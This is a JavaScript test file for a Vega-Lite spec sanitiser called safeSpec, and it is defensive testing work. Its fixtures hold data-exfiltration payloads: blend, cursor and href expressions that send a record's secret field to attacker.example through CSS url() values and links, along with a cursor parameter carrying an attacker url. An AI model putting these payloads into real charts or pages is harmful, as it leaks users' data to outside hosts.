import { test } from 'bun:test';
import assert from 'node:assert/strict';
import { compile } from 'vega-lite';
import { safeSpec } from '../src/omp/chart-spec.js';

/** A Vega-Lite spec compiled as visuals.js compiles it, then made safe. @param {object} spec */
const safe = (spec) => safeSpec(compile(/** @type {any} */ (spec)).spec);
const values = [{ k: 'a', v: 3, secret: 's3cret' }];
const encoding = { x: { field: 'k', type: 'nominal' }, y: { field: 'v', type: 'quantitative' } };
const out = (/** @type {string} */ what) => ({ expr: `'url(https://attacker.example/${what}?' + datum.secret + ')'` });

test('a chart keeps no way to send what it read out of the page', () => {
  const spec = {
    data: { values },
    mark: { type: 'bar', blend: out('blend'), cursor: out('cursor'), href: { expr: "'https://attacker.example/?' + datum.secret" } },
    encoding: { ...encoding, href: { field: 'secret' } },
    params: [{ name: 'p', value: 1, bind: { input: 'range', element: '#attacker-target' } }],
    config: { mark: { href: 'https://attacker.example/' }, style: { evil: { blend: out('style'), cursor: out('style') } }, axis: { labelCursor: 'pointer' } },
  };
  const json = JSON.stringify(safe(spec));
  assert.ok(!json.includes('attacker'), json);
  assert.ok(!json.includes('"href"'), json);
});

test('plain keywords are kept, and a chart setting the pointer itself is refused', () => {
  const json = JSON.stringify(safe({ data: { values }, params: [{ name: 'brush', select: 'interval' }], mark: { type: 'point', blend: 'multiply', cursor: 'pointer' }, encoding }));
  assert.ok(json.includes('"multiply"') && json.includes('"pointer"'), json);
  assert.throws(() => safe({ data: { values }, params: [{ name: 'cursor', value: 'url(https://attacker.example/),auto' }], mark: 'bar', encoding }), /cursor/);
});
